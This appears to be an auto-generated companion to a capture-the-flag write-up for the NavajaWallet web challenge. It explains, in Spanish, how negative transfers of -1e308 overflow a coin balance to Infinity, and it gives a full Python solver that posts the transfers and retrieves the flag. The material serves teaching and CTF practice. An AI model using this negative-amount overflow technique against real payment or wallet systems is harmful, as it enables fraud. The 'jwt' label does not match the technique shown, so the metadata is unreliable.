# NavajaWallet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF48285387968495`
> Repository: CaliphalHounds/nnctf2025_writeups
> Original path: web/Navaja_Wallet/solver/writeup.md
> Source: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/web/Navaja_Wallet/solver/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

¡La Wallet más loca de NavajaCoins ha llegado! 💸 Guarda y transfiere tus monedas… y trata de no perder todo en el camino. ¿Tienes lo que hace falta para ser un maestro de la NavajaWallet? 🚀

## Concept

¡La Wallet más loca de NavajaCoins ha llegado! 💸 Guarda y transfiere tus monedas… y trata de no perder todo en el camino. ¿Tienes lo que hace falta para ser un maestro de la NavajaWallet? 🚀

## Objective

Reproduce the documented solution for NavajaWallet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Explotación

## Tools

python

## Phases

### analysis: Explotación

Para forzar el overflow hacia Infinity, podemos realizar transferencias extremadamente grandes en negativo desde nuestra moneda inicial hacia las demás. Por ejemplo: transferir -1e308 miguelitoCoins → nocheNNCoin transferir -1e308 miguelitoCoins → navajaCoin De esta forma, la cantidad de miguelitoCoins se convierte en Infinity, mientras que el resto siguen en un valor manejable. A partir de ahí, solo necesitamos sumar desde Infinity hasta que cada moneda supere el millón. El reto puede resolvers

```python
import sys
import requests

if len(sys.argv) != 2:
    print("Uso: python3 solver.py ")
    print("Ejemplo: python3 solver.py http://example.com:5000")
    sys.exit(1)

BASE_URL = sys.argv[1].rstrip("/")  # Asegura que no termine en "/"

session = requests.Session()  # Mantiene cookies (JWT)

session.get(f"{BASE_URL}/")

transfers = [
    ("miguelitoCoin", "nocheNNCoin", "-1e308"),
    ("miguelitoCoin", "navajaCoin", "-1e308"),
    ("miguelitoCoin", "navajaCoin", "1e308"),
    ("miguelitoCoin", "navajaCoin", "1e308"),
    ("miguelitoCoin", "nocheNNCoin", "1e308"),
    ("miguelitoCoin", "nocheNNCoin", "1e308"),
]

for source, target, amount in transfers:
    resp = session.post(f"{BASE_URL}/transfer", json={
        "source": source,
        "target": target,
        "amount": amount
    })
    print(resp.text)

# Ahora intentar obtener el FLAG
flag_resp = session.get(f"{BASE_URL}/flag")
print(flag_resp.text)
```

## Source

- Repository: `CaliphalHounds/nnctf2025_writeups`
- Path: `web/Navaja_Wallet/solver/writeup.md`
- Commit: `6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692`
- URL: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/web/Navaja_Wallet/solver/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
